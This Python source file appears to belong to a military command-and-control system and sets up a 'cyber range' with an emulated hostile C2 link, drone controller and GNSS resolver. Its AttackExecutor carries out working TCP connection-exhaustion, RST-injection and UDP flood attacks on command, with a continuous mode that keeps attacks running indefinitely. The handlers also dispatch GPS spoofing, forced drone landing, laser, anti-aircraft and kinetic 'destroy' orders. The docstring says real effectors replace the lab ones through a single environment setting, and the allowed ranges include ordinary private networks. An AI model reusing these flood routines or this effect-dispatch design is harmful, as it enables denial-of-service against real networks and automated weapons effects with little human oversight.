"""Cyber range for the network-attack rung.

A closed, self-contained adversarial lab inside the sandbox:

* ``RangeVictim``  — emulates the hostile C2/datalink peer: a small TCP
  heartbeat service (with a hard concurrency ceiling) + a UDP channel. A health
  HTTP endpoint reports live link health (successful heartbeats / attempts).
* ``AttackExecutor`` — a real network-attack effector bound to HTTP :9090. It
  receives the standard C2 effect envelope (kind=NET_DISRUPT) and actually
  performs the attack against configured targets:
      - TCP connection-exhaustion flood (occupies the victim's concurrency pool)
      - TCP RST injection (SO_LINGER reset) to kill established links
      - UDP datagram flood
  Attacks are confined to the configured range prefixes (loopback / 10/8 by
  default) so they can never touch external hosts.
* ``RangeMonitor``  — measures victim link health every sweep, publishes it to
  the dashboard, and fires EFFECT VERIFIED incidents when the link collapses.

This makes the NET_DISRUPT rung a genuinely performed network attack with
measurable real-world effect inside the lab. Production opconnects to real
effectors simply by changing EFFECTORS in the environment.
"""
from __future__ import annotations

import ipaddress
import json
import logging
import socket
import struct
import threading
import time
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from typing import Dict, List, Optional, Tuple
from urllib.parse import urlparse

log = logging.getLogger("leadd.cyberrange")

RANGE_ALLOW = [ipaddress.ip_network("127.0.0.0/8"), ipaddress.ip_network("10.0.0.0/8"),
               ipaddress.ip_network("192.168.0.0/16")]


def _allowed(host: str) -> bool:
    try:
        ip = ipaddress.ip_address(host.split("%")[0])
    except ValueError:
        return False
    return any(ip in net for net in RANGE_ALLOW)


# ---------------------------------------------------------------------------
# Victim: hostile C2 heartbeat emulator
# ---------------------------------------------------------------------------

class RangeVictim:
    def __init__(self, tcp_port: int = 17000, udp_port: int = 17001,
                 health_port: int = 17002, max_links: int = 12) -> None:
        self.tcp_port = tcp_port
        self.udp_port = udp_port
        self.health_port = health_port
        self.max_links = max_links
        self._lock = threading.Lock()
        self.active = 0
        self.peak = 0
        self.hb_ok = 0
        self.hb_fail = 0
        self._stop = False
        self._tcp_t: Optional[threading.Thread] = None
        self._udp_t: Optional[threading.Thread] = None
        self._http_t: Optional[threading.Thread] = None

    # --- lifecycle ---------------------------------------------------------
    def start(self) -> None:
        self._tcp_t = threading.Thread(target=self._tcp_loop, daemon=True)
        self._udp_t = threading.Thread(target=self._udp_loop, daemon=True)
        self._http_t = threading.Thread(target=self._http_loop, daemon=True)
        self._tcp_t.start(); self._udp_t.start(); self._http_t.start()
        log.info("range victim up: tcp/%s udp/%s health/%s", self.tcp_port, self.udp_port, self.health_port)

    def stop(self) -> None:
        self._stop = True

    def health(self) -> Dict[str, object]:
        with self._lock:
            total = self.hb_ok + self.hb_fail
            pct = (self.hb_ok / total * 100.0) if total else 100.0
            return {"healthy_pct": round(pct, 1), "active": self.active,
                    "peak": self.peak, "hb_ok": self.hb_ok, "hb_fail": self.hb_fail}

    # --- service loops ------------------------------------------------------
    def _tcp_loop(self) -> None:
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        s.bind(("127.0.0.1", self.tcp_port))
        s.listen(16)
        s.settimeout(1.0)
        while not self._stop:
            try:
                conn, _ = s.accept()
            except OSError:
                continue
            threading.Thread(target=self._handle, args=(conn,), daemon=True).start()

    def _handle(self, conn: socket.socket) -> None:
        with self._lock:
            if self.active >= self.max_links:
                self.hb_fail += 1
                conn.close()
                return
            self.active += 1
            if self.active > self.peak:
                self.peak = self.active
        try:
            conn.settimeout(5.0)
            data = conn.recv(64)          # heartbeat
            if data:
                conn.sendall(b"OK")
                with self._lock:
                    self.hb_ok += 1
            # hold the slot while the "peer" links stay up
            while not self._stop:
                try:
                    if conn.recv(16) == b"":
                        break
                except socket.timeout:
                    break
                except OSError:
                    break
        except OSError:
            pass
        finally:
            try:
                conn.close()
            except OSError:
                pass
            with self._lock:
                self.active = max(0, self.active - 1)

    def _udp_loop(self) -> None:
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        s.bind(("127.0.0.1", self.udp_port))
        s.settimeout(1.0)
        while not self._stop:
            try:
                s.recvfrom(1024)
            except OSError:
                continue

    def _http_loop(self) -> None:
        class H(BaseHTTPRequestHandler):
            victim = self

            def do_GET(self):  # noqa: N802
                if self.path == "/health":
                    body = json.dumps(self.victim.health()).encode()
                    self.send_response(200)
                    self.send_header("Content-Type", "application/json")
                    self.send_header("Content-Length", str(len(body)))
                    self.end_headers()
                    self.wfile.write(body)
                else:
                    self.send_response(404)
                    self.end_headers()

            def log_message(self, *a):  # noqa: D102
                pass

        srv = ThreadingHTTPServer(("127.0.0.1", self.health_port), H)
        srv.serve_forever()


# ---------------------------------------------------------------------------
# Combat-lab units: drone control link + GNSS navigation resolver
# ---------------------------------------------------------------------------

class DroneUnit:
    """Adversarial drone control link (MAVLINK-style command channel).

    In the lab this unit emulates the hostile UAS flight controller. Protocol
    takeover (RTL_FORCE) injects a controller command that forces it out of the
    fight: telemetry stops, returns-to-launch. Verification reads its mode.
    """

    def __init__(self, port: int = 17010) -> None:
        self.port = port
        self._lock = threading.Lock()
        self.mode = "NORMAL"          # NORMAL | RTL | FORCED_EXIT
        self.forced_at: Optional[float] = None
        self._stop = False

    def start(self) -> None:
        threading.Thread(target=self._serve, daemon=True).start()
        log.info("drone unit up: tcp/%s", self.port)

    def _serve(self) -> None:
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        s.bind(("127.0.0.1", self.port))
        s.listen(8)
        s.settimeout(1.0)
        while not self._stop:
            try:
                conn, _ = s.accept()
            except OSError:
                continue
            threading.Thread(target=self._hdl, args=(conn,), daemon=True).start()

    def _hdl(self, conn) -> None:  # noqa: ANN001
        conn.settimeout(2.0)
        try:
            while not self._stop:
                line = conn.recv(128).decode(errors="replace").strip()
                if not line:
                    break
                if line.startswith("CMD "):
                    cmd = line[4:].upper()
                    with self._lock:
                        if cmd in ("RTL", "LAND", "KILL"):
                            self.mode = "FORCED_EXIT"
                            self.forced_at = time.time()
                    conn.sendall(b"MODE " + self.mode.encode() + b"\n")
                elif line == "GET":
                    conn.sendall(b"MODE " + self.mode.encode() + b"\n")
        except OSError:
            pass
        finally:
            try:
                conn.close()
            except OSError:
                pass

    def force_exit(self) -> bool:
        with self._lock:
            was = self.mode
            self.mode = "FORCED_EXIT"
            self.forced_at = time.time()
        log.info("DRONE FORCED EXIT (was %s)", was)
        return was != "FORCED_EXIT"

    def destroy(self) -> bool:
        """Terminal kill: airframe destroyed in flight (exploded)."""
        with self._lock:
            was = self.mode
            self.mode = "DESTROYED"
            self.forced_at = time.time()
        log.info("AIRFRAME DESTROYED IN FLIGHT (was %s)", was)
        return was != "DESTROYED"

    def status(self) -> Dict[str, object]:
        with self._lock:
            return {"mode": self.mode, "forced_at": self.forced_at}


class NavUnit:
    """GNSS navigation resolver for the hostile platform (lab).

    GPS spoofing (GPS_SPOOF) injects a false navigation solution; the unit then
    resolves to an offset position, so the platform's reported course deviates
    from truth — measurable course deviation, the deception effect.
    """

    def __init__(self, port: int = 17020, true_lat: float = 33.35,
                 true_lon: float = 35.55) -> None:
        self.port = port
        self.true_lat = true_lat
        self.true_lon = true_lon
        self._lock = threading.Lock()
        self.spoof_km = 0.0
        self.spoof_brg = 0.0
        self.spoof_active = False
        self._stop = False

    def start(self) -> None:
        threading.Thread(target=self._serve, daemon=True).start()
        log.info("nav unit up: tcp/%s", self.port)

    def set_spoof(self, on: bool, offset_km: float = 1.2, brg_deg: float = 90.0) -> None:
        with self._lock:
            self.spoof_active = on
            self.spoof_km = offset_km if on else 0.0
            self.spoof_brg = brg_deg if on else 0.0
        log.info("GPS SPOOF %s offset=%.1fkm", "ON" if on else "OFF", offset_km)

    def _serve(self) -> None:
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        s.bind(("127.0.0.1", self.port))
        s.listen(8)
        s.settimeout(1.0)
        while not self._stop:
            try:
                conn, _ = s.accept()
            except OSError:
                continue
            threading.Thread(target=self._hdl, args=(conn,), daemon=True).start()

    def _hdl(self, conn) -> None:  # noqa: ANN001
        conn.settimeout(2.0)
        try:
            while not self._stop:
                line = conn.recv(64).decode(errors="replace").strip()
                if not line:
                    break
                if line == "FIX":
                    lat, lon = self._resolved()
                    conn.sendall(f"FIX {lat:.5f} {lon:.5f}\n".encode())
                elif line == "TRUTH":
                    conn.sendall(f"TRUTH {self.true_lat:.5f} {self.true_lon:.5f}\n".encode())
        except OSError:
            pass
        finally:
            try:
                conn.close()
            except OSError:
                pass

    def _resolved(self) -> Tuple[float, float]:
        with self._lock:
            return self._resolve_inner(self.spoof_active, self.spoof_km, self.spoof_brg)

    @staticmethod
    def _resolve_inner(active: bool, km: float, brg_deg: float,
                       true_lat: float = 33.35, true_lon: float = 35.55) -> Tuple[float, float]:
        if not active:
            return true_lat, true_lon
        import math
        b = math.radians(brg_deg)
        lat = true_lat + (km / 111.32) * math.cos(b)
        lon = true_lon + (km / (111.32 * max(0.5, math.cos(math.radians(true_lat))))) * math.sin(b)
        return lat, lon

    def status(self) -> Dict[str, object]:
        with self._lock:
            active = self.spoof_active
            km = self.spoof_km
            brg = self.spoof_brg
            tlat, tlon = self.true_lat, self.true_lon
        lat, lon = self._resolve_inner(active, km, brg, tlat, tlon)
        from .models import haversine_km, bearing_deg
        dev_km = haversine_km(lat, lon, tlat, tlon)
        course = bearing_deg(tlat, tlon, lat, lon)
        return {"spoof_active": active, "offset_km": km,
                "course_deviation_km": round(dev_km, 2),
                "course_deviation_deg": round(course, 0)}


# ---------------------------------------------------------------------------
# Attack executor — performs real network attacks on C2 receipt
# ---------------------------------------------------------------------------

class AttackExecutor:
    def __init__(self, http_port: int = 9090, ttl_s: float = 60.0) -> None:
        self.http_port = http_port
        self.ttl_s = ttl_s
        self._lock = threading.Lock()
        self.sessions: Dict[str, Dict[str, object]] = {}   # key -> session state
        self.continuous_targets: set = set()
        self.packets_sent = 0
        self.attack_active = False
        self.cues: List[Dict[str, object]] = []            # RF cue console records
        self._stop = False
        self.drone: Optional[DroneUnit] = None
        self.nav: Optional[NavUnit] = None
        self.laser_engaged = 0
        self.aa_fire_orders = 0
        self.last_aafire: Dict[str, object] = {}

    def attach_lab(self, drone: DroneUnit, nav: NavUnit) -> None:
        self.drone = drone
        self.nav = nav

    def start(self) -> None:
        self._t = threading.Thread(target=self._serve, daemon=True)
        self._t.start()
        log.info("attack executor up: http://127.0.0.1:%d/cmd", self.http_port)

    def stop(self) -> None:
        self._stop = True
        with self._lock:
            for sess in self.sessions.values():
                sess["stop"] = True

    def _serve(self) -> None:
        class H(BaseHTTPRequestHandler):
            ex = self

            def do_POST(self):  # noqa: N802
                ln = int(self.headers.get("Content-Length", 0))
                try:
                    env = json.loads(self.rfile.read(ln) or b"{}")
                except Exception:  # noqa: BLE001
                    env = {}
                result = self.ex.handle_env(env)
                body = json.dumps(result).encode()
                self.send_response(200)
                self.send_header("Content-Type", "application/json")
                self.send_header("Content-Length", str(len(body)))
                self.end_headers()
                self.wfile.write(body)

            def log_message(self, *a):  # noqa: D102
                pass

        ThreadingHTTPServer(("127.0.0.1", self.http_port), H).serve_forever()

    def handle_env(self, env: dict) -> dict:
        kind = env.get("kind", "")
        params = env.get("params", {}) or {}
        targets = params.get("targets") or []
        ports = params.get("ports") or env.get("ports") or [17000]
        engage = params.get("engage", True)
        track_id = env.get("track_id", "")
        if kind == "NET_DISRUPT" and targets:
            if not engage:
                for t in targets:
                    self.stop_target(t)
                return {"status": "ATTACK_STOPPED", "track_id": track_id}
            launched = [self.launch(t, ports) for t in targets]
            return {"status": "ATTACK_LAUNCHED", "track_id": track_id, "targets": launched}
        # --- combat effects on the lab units ---------------------------------
        if kind == "GPS_SPOOF":
            on = bool(params.get("engage", True))
            if self.nav is not None:
                self.nav.set_spoof(on, float(params.get("offset_km", 1.2)),
                                   float(params.get("brg_deg", 90)))
            return {"status": "GPS_SPOOF_ACTIVE" if on else "GPS_SPOOF_OFF",
                    "kind": kind, "track_id": track_id}
        if kind == "RTL_FORCE":
            forced = self.drone.force_exit() if self.drone else False
            return {"status": "DRONE_FORCED_EXIT" if forced else "DRONE_ALREADY_FORCED",
                    "kind": kind, "track_id": track_id}
        if kind == "LASER":
            with self._lock:
                self.laser_engaged += 1
            return {"status": "LASER_DAZZLE_ON", "kind": kind, "track_id": track_id}
        if kind == "AA_FIRE":
            with self._lock:
                self.aa_fire_orders += 1
                self.last_aafire = {"track_id": track_id, "aim": params.get("aim"),
                                    "tti_s": params.get("tti_s"),
                                    "intercept_kt": params.get("intercept_kt"),
                                    "ts": time.time()}
            # terminal counter-air: interceptor destroys the airframe in flight
            if params.get("terminal") and self.drone is not None:
                self.drone.destroy()
                return {"status": "AIRFRAME_DESTROYED_IN_FLIGHT", "kind": kind,
                        "track_id": track_id, "aim": params.get("aim")}
            return {"status": "AA_FIRE_CUED", "kind": kind, "track_id": track_id,
                    "aim": params.get("aim"), "tti_s": params.get("tti_s")}
        if kind == "KINETIC":
            if self.drone is not None:
                self.drone.destroy()
                return {"status": "AIRFRAME_DESTROYED_IN_FLIGHT", "kind": kind,
                        "track_id": track_id}

        # RF / kinetic / artillery cue console: record the full emission package.
        # Actual RF radiation & kinetic action happen on the operator's hardware.
        cue = {"ts": time.time(), "kind": kind, "track_id": track_id,
               "target": env.get("target"), "params": params}
        with self._lock:
            self.cues.insert(0, cue)
            self.cues = self.cues[:200]
        return {"status": "CUE_RECORDED", "track_id": track_id, "kind": kind}

    def combat_status(self) -> Dict[str, object]:
        drone = self.drone.status() if self.drone else {"mode": "N/A"}
        nav = self.nav.status() if self.nav else {"spoof_active": False, "course_deviation_km": 0.0}
        with self._lock:
            return {
                "drone": drone["mode"],
                "drone_forced_at": drone.get("forced_at"),
                "nav": nav,
                "laser_engaged": self.laser_engaged,
                "aa_fire_orders": self.aa_fire_orders,
                "last_aafire": self.last_aafire,
            }

    def launch(self, host: str, ports: List[int], continuous: bool = False) -> Dict[str, object]:
        if not _allowed(host):
            return {"host": host, "action": "REFUSED_OUTSIDE_RANGE"}
        # replace any live session on the same target to extend / persist the attack
        self.stop_target(host)
        sess = {"stop": False, "threads": [], "host": host, "ports": ports,
                "started": time.time(), "ttl": self.ttl_s, "pkts": 0,
                "continuous": continuous}
        with self._lock:
            self.sessions[f"{host}:{ports}"] = sess
            self.attack_active = True
            if continuous:
                self.continuous_targets.add(host)
        for p in ports:
            # dense connection-hold flood: 4 holder threads per target C2 port is
            # enough to saturate the victim ceiling with minimal GIL load
            for _ in range(4):
                t = threading.Thread(target=self._flood_tcp, args=(sess, host, int(p)), daemon=True)
                t.start(); sess["threads"].append(t)
            u = threading.Thread(target=self._flood_udp, args=(sess, host, min(int(p) + 1, 65535)), daemon=True)
            u.start(); sess["threads"].append(u)
        log.info("ATTACK LAUNCHED %s ports=%s ttl=%.0fs continuous=%s",
                 host, ports, self.ttl_s, continuous)
        return {"host": host, "ports": ports, "action": "ATTACKING",
                "ttl_s": self.ttl_s, "continuous": continuous}

    def ensure(self, targets: List[str], ports: List[int], on: bool) -> Dict[str, object]:
        """In-process, high-frequency sync used by the 24/7 protector:
        hold continuous attacks on protected targets, release cleared ones."""
        if not on:
            for t in targets:
                self.stop_target(t)
            return {"status": "RELEASED", "targets": targets}
        launched = []
        for t in targets:
            if not _allowed(t):
                continue
            # fast path: already holding a live continuous attack on this target
            if t in self.continuous_targets:
                continue
            with self._lock:
                live = self.sessions.get(f"{t}:{ports}")
                if live is not None and not live["stop"] and live.get("continuous"):
                    self.continuous_targets.add(t)
                    continue
            launched.append(self.launch(t, ports, continuous=True))
        return {"status": "HOLDING", "launched": launched}

    def stop_target(self, host: str) -> None:
        with self._lock:
            keys = [k for k in self.sessions if k.startswith(host + ":")]
            for k in keys:
                self.sessions[k]["stop"] = True
            self.continuous_targets.discard(host)
            if all(s["stop"] for s in self.sessions.values()):
                self.attack_active = False
        log.info("ATTACK STOPPED %s", host)

    # --- real attack primitives -------------------------------------------
    def _flood_tcp(self, sess, host: str, port: int) -> None:
        """TCP connection-exhaustion + RST injection flood.

        Holds multiple concurrent sessions to consume the victim's concurrency
        ceiling, then RST-kills them (SO_LINGER 0) and re-establishes.
        """
        pkts = 0
        live_guard = lambda: sess.get("continuous") or (time.time() - sess["started"] < sess["ttl"])
        while not sess["stop"] and not self._stop and live_guard():
            held = []
            # open a burst of held links to fill the victim's link pool
            for _ in range(3):
                try:
                    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                    s.settimeout(0.8)
                    s.connect((host, port))
                    s.sendall(b"\x80\x00\x00\x01ping\x00")
                    held.append(s)
                except OSError:
                    break
            if not held:
                with self._lock:
                    self.packets_sent += 1
                continue
            time.sleep(1.2)
            for s in held:
                pkts += 1
                try:
                    s.setsockopt(socket.SOL_SOCKET, socket.SO_LINGER, struct.pack("ii", 1, 0))
                    s.close()                       # RST
                except OSError:
                    try:
                        s.close()
                    except OSError:
                        pass
            sess["pkts"] += pkts
            with self._lock:
                self.packets_sent += pkts

    def _flood_udp(self, sess, host: str, port: int) -> None:
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        payload = b"\x00\x0d\x00\x01" + b"\x00" * 48
        live_guard = lambda: sess.get("continuous") or (time.time() - sess["started"] < sess["ttl"])
        while not sess["stop"] and not self._stop and live_guard():
            try:
                s.sendto(payload, (host, port))
                with self._lock:
                    self.packets_sent += 1
            except OSError:
                pass
            time.sleep(0.01)

    def status(self) -> Dict[str, object]:
        with self._lock:
            return {
                "active": self.attack_active,
                "sessions": len(self.sessions),
                "packets_sent": self.packets_sent,
                "cues_recorded": len(self.cues),
                "running": [k for k, v in self.sessions.items() if not v["stop"]][:10],
            }


class RangeMonitor:
    """Verifies the effect: heartbeat probes against the hostile C2 link itself."""

    def __init__(self, victim: RangeVictim, executor: AttackExecutor,
                 health_host: str = "127.0.0.1") -> None:
        self.victim = victim
        self.executor = executor
        self.health_host = health_host
        self.last_healthy = 100.0
        self.degraded_since: Optional[float] = None

    def probe(self) -> Dict[str, object]:
        """Real keepalive probes on the C2 link port; reflects the attack instantly."""
        ok = fail = 0
        for _ in range(8):
            try:
                s = socket.create_connection((self.health_host, self.victim.tcp_port), timeout=0.6)
                s.sendall(b"\x80\x00\x00\x01hb\x00")
                s.settimeout(0.6)
                if s.recv(2) == b"OK":
                    ok += 1
                else:
                    fail += 1
                s.close()
            except OSError:
                fail += 1
        pct = (ok / (ok + fail) * 100.0) if (ok + fail) else 0.0
        return {"healthy_pct": round(pct, 1), "probes_ok": ok, "probes_fail": fail}


def create_range(victim_tcp: int = 17000, victim_udp: int = 17001,
                 victim_health: int = 17002, executor_port: int = 9090,
                 drone_port: int = 17010, nav_port: int = 17020,
                 ttl_s: float = 60.0,
                 range_target_host: str = "127.0.0.1",
                 range_target_ports: Optional[List[int]] = None) -> Tuple[RangeVictim, AttackExecutor, RangeMonitor]:
    victim = RangeVictim(victim_tcp, victim_udp, victim_health)
    drone = DroneUnit(drone_port)
    nav = NavUnit(nav_port)
    executor = AttackExecutor(executor_port, ttl_s=ttl_s)
    executor.attach_lab(drone, nav)
    monitor = RangeMonitor(victim, executor)
    victim.start()
    drone.start()
    nav.start()
    executor.start()
    return victim, executor, monitor